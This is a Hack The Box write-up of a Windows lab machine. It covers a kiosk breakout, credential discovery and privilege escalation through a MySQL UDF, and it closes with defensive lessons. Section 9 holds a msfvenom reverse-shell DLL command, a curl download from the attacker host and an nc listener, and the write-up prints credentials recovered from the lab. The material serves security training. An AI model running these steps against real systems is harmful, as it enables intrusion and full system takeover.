# HTB - Touch | Write-up

## 1. Introduction

**Platform:** Hack The Box  
**Machine:** Touch  
**Operating System:** Windows  
**Difficulty:** Easy  
**Target IP:** `10.129.164.140` (changed to `10.129.164.162` after a machine reboot)

### Overview

This write-up documents the security assessment of the Touch machine on Hack The Box.

The objective is to identify exposed services, investigate the kiosk web application used for passenger check-in, obtain initial access, and analyze the system to understand the privilege escalation path.

During the assessment, several technologies and services were encountered:

- RDP
- WinRM / RPC (MSRPC)
- A kiosk web application (API on port 8443)
- MySQL
- MySQL UDF privilege escalation

The assessment demonstrates how weak protection of a client-facing kiosk application, credential disclosure in local files, and an insecure MySQL configuration can be chained together to fully compromise a Windows system.

---

## 2. Reconnaissance

### 2.1. Port Scanning

The first step is to identify the services running on the target machine.

A full TCP port scan was performed with Nmap:

```bash
nmap -A -p- -Pn -n 10.129.164.140
```

Among the results, HTTP, RDP, RPC, and WinRM ports were of particular interest.

![Nmap Scan](images/nmap-scan.png)

### 2.2. RPC Enumeration

RPC enumeration was first attempted with enum4linux-ng:

```bash
enum4linux-ng -A 10.129.164.140
```

The output did not return any useful information.

![enum4linux-ng Output](images/enum4linux-output.png)

An additional attempt was made to query MSRPC information using rpcdump:

```bash
rpcdump -p 135 10.129.164.140
```

Nothing relevant was identified.

![rpcdump Output](images/rpcdump-output.png)

---

## 3. Web Application Analysis (Port 8443)

### 3.1. Initial Inspection

A web server was found on port 8443. Accessing it presented a page requesting a device password — a passenger check-in kiosk application.

![Kiosk Login Page](images/kiosk-login.png)

Since authentication relied on a single input field, brute-forcing the password was considered. Before doing so, the application itself was reviewed more closely.

### 3.2. Analyzing Requests with Burp Suite

Reviewing the page source revealed nothing of interest, so Burp Suite was launched to inspect the HTTP traffic.

Clicking the **Scan Staff Badge** button sends a POST request to `/login/badge` with no body:

![Badge Request](images/badge-request.png)

An attempt was made to manually add a `badge` parameter to the request, hoping the server would accept it and return additional information, but this was unsuccessful:

![Badge Parameter Attempt](images/badge-parameter-attempt.png)

### 3.3. Directory Brute-Forcing (dirb)

dirb was used to search for hidden paths on the web server:

```bash
dirb http://10.129.164.140:8443
```

The brute-force revealed a hidden path: `/api`.

![Dirb Root Scan](images/dirb-root.png)

The `/api` path was enumerated further:

```bash
dirb http://10.129.164.140:8443/api
```

Two additional paths were discovered: `/scan` and `/status`.

![Dirb API Scan](images/dirb-api.png)

### 3.4. The /api/status Endpoint

Requesting `http://10.129.164.140:8443/api/status` returned information about the device, including its serial number:

![API Status Response](images/api-status.png)

---

## 4. Credential Discovery and Dashboard Access

### 4.1. Serial Number as Password

The `device` field value was tried as a password, followed by the `serial` value from `/api/status`. The serial number turned out to be the correct password, granting access to the device dashboard.

**Kiosk Password:** `NX-DH-2024-B7042`

![Dashboard Access](images/dashboard-access.png)

The dashboard displayed a Windows username and password, suggesting WinRM, rpcclient, or RDP could be used to connect:

![Dashboard Credentials](images/dashboard-credentials.png)

### 4.2. WinRM Attempt

An attempt was made to connect via WinRM using the discovered credentials:

```bash
evil-winrm -i 10.129.164.140 -u KioskUser
# Password: K!0sk2026#
```

The connection was unsuccessful.

![WinRM Attempt](images/winrm-attempt.png)

### 4.3. RDP Access

Connecting with the same credentials over RDP succeeded. After connecting, a language selection prompt appeared:

![RDP Language Prompt](images/rdp-language.png)

---

## 5. Working with the Kiosk Application

### 5.1. Entering a Booking Reference

After selecting a language, the application required a booking reference to continue:

![Booking Reference Prompt](images/booking-prompt.png)

**Booking Details:** `Jenny Crawford` / `KS7X2M` (found on an information placard next to the machine)

After entering the booking details, the application proceeded to the passport scan step:

![Scan Passport Step](images/scan-passport.png)

### 5.2. Scanner Error

During testing, the RDP session became unresponsive and required a machine reboot; from this point the target IP changed to `10.129.164.162`.

It was noticed that disabling all scanners (via the Power On buttons) and then clicking **Scan passport** on the remote session caused the application to throw an error:

![Scanner Error 1](images/off-scanner.png)
![Scanner Error 2](images/scanner-error-2.png)

Clicking the link in the error message opened Microsoft Edge:

![Edge Browser Opened](images/edge-opened.png)

---

## 6. Breaking Out of the Kiosk via the Browser

### 6.1. Browsing the Filesystem via file://

Using the newly accessible Edge browser and the `file://` protocol, it became possible to freely enumerate the server's filesystem (for readability, `/` is used in place of Windows' `\`, which Windows accepts interchangeably):

![Filesystem Browsing](images/filesystem-browsing.png)

### 6.2. User Flag

The file `user.txt` was found at `C:/Users/KioskUser/Desktop/`:

![User Flag](images/user-flag.png)

**Result:** the user flag (`user.txt`) was successfully retrieved.

---

## 7. Discovering the HTB Airways Files

### 7.1. Locating the Files

Further exploration revealed several files under `C:/Users/All Users/HTB Airways`:

![HTB Airways Files](images/htb-airways-files.png)

Only two files were accessible: `refresh-dates.bat` and `refresh-dates.sql`.

### 7.2. MySQL Credentials

`refresh-dates.bat` contained credentials for connecting to the MySQL database:

**MySQL username:** `root`  
**MySQL password:** `HTB@irw4ys_DB!2026`

![MySQL Credentials](images/mysql-credentials.png)

These credentials were tried against WinRM as well, without success.

---

## 8. Obtaining an Interactive Shell

### 8.1. Downloading cmd.exe via the Browser

Since `C:/Windows/System32/cmd.exe` is an executable file, navigating to it in the browser triggers a download. The downloaded `cmd.exe` was opened directly:

![cmd.exe Download](images/cmdexe-download.png)

### 8.2. Enumerating Groups and Privileges

The current user's groups were checked:

```bash
whoami /groups
```

Of note was membership in `KIOSK-042\Printer Administrators`:

![whoami Groups](images/whoami-groups.png)

`whoami /priv` was also run, revealing nothing of interest:

```bash
whoami /priv
```

![whoami Priv](images/whoami-priv.png)

---

## 9. Privilege Escalation via MySQL UDF

### 9.1. Connecting to MySQL

Using the credentials found in `refresh-dates.bat`, a connection to MySQL was established:

![MySQL Login](images/mysql-login.png)

### 9.2. Enumerating Databases

```sql
show databases;
```

Nothing of significance was found among the listed databases.

![MySQL Databases](images/mysql-databases.png)

### 9.3. Writable Plugin Directory

Further inspection of filesystem paths showed that `C:/MySQL/lib/plugin` was writable, allowing a custom library (plugin) to be placed there for MySQL to load:

![Writable Plugin Directory](images/plugin-dir-writable.png)

`icacls C:/MySQL/bin` revealed that the MySQL service runs as `NT AUTHORITY\LocalSystem`. Placing and executing a custom DLL through MySQL's UDF (User Defined Function) mechanism would therefore allow SYSTEM-level code execution:

![MySQL Service Permissions](images/mysql-service-perms.png)

### 9.4. Generating the Payload

A reverse shell DLL payload was generated with msfvenom:

```bash
msfvenom -p windows/x64/shell_reverse_tcp LHOST=10.10.16.219 LPORT=9005 -f dll -o shell.dll
```

![Payload Generation](images/payload-generation.png)

### 9.5. Transferring the DLL

A local HTTP server was started to serve the file:

```bash
python3 -m http.server 8000
```

On the Windows side, the file was downloaded with:

```bash
curl -O http://10.10.16.219:8000/shell.dll
```

![DLL Download](images/dll-download.png)

The downloaded `shell.dll` was moved into `C:/MySQL/lib/plugin`.

### 9.6. Triggering the Payload

Before execution, a listener was started:

```bash
nc -lvnp 9005
```

After reconnecting to MySQL as `root`, a user-defined function (UDF) was created referencing an exported function from `shell.dll`. Calling this function triggered immediate execution, resulting in a reverse connection with SYSTEM privileges:

![UDF Reverse Shell](images/udf-reverse-shell.png)

---

## 10. Root Flag

After obtaining a reverse connection as `NT AUTHORITY\SYSTEM`, the `root.txt` file was read, completing the machine.

**Result:** the root flag (`root.txt`) was successfully retrieved.

---

## 11. Conclusion

The Touch machine demonstrated how weaknesses in a client-facing kiosk application, combined with an insecure backend configuration, can be chained together to fully compromise a Windows system.

The assessment began with analysis of the kiosk web application on port 8443, where directory brute-forcing revealed a hidden API exposing the device's serial number, which turned out to be the password for the device's management dashboard.

The dashboard exposed Windows user credentials, which, combined with a bug in the kiosk's scanner workflow, allowed breaking out into the Microsoft Edge browser and, via the `file://` protocol, freely enumerating the server's filesystem outside the kiosk's intended restrictions.

This led to discovery of the user flag as well as a configuration file containing MySQL credentials. Further analysis of file permissions revealed that the MySQL plugin directory — used by a service running as `NT AUTHORITY\LocalSystem` — was writable, enabling privilege escalation via the MySQL User Defined Function mechanism and full system compromise.

### Key Findings

| Finding | Description |
|---|---|
| Weak API Protection | The `/api/status` endpoint exposed the device serial number, which doubled as the dashboard password |
| Kiosk Breakout | A scanner error allowed escaping into a full Microsoft Edge browser |
| file:// Restriction Bypass | The `file://` protocol in the browser allowed free enumeration of the server's filesystem |
| Credential Disclosure | MySQL `root` credentials were stored in plaintext in `refresh-dates.bat` |
| Insecure Permissions | The MySQL plugin directory was writable by a low-privileged user |
| MySQL UDF Privilege Escalation | The MySQL service, running as `NT AUTHORITY\LocalSystem`, allowed arbitrary code execution via a loaded DLL |

### Lessons Learned

This machine highlights several important security principles:

- Kiosk-style client applications should never allow escaping into a full browser or the underlying OS on failure.
- API endpoints should not expose device identifiers that can double as credentials.
- Credentials should never be stored in plaintext in scripts or configuration files.
- Directories used by privileged services (such as a database's plugin directory) must not be writable by low-privileged users.
- Database services should not run with `NT AUTHORITY\SYSTEM` privileges unless strictly necessary.

---

**End of Write-up.**
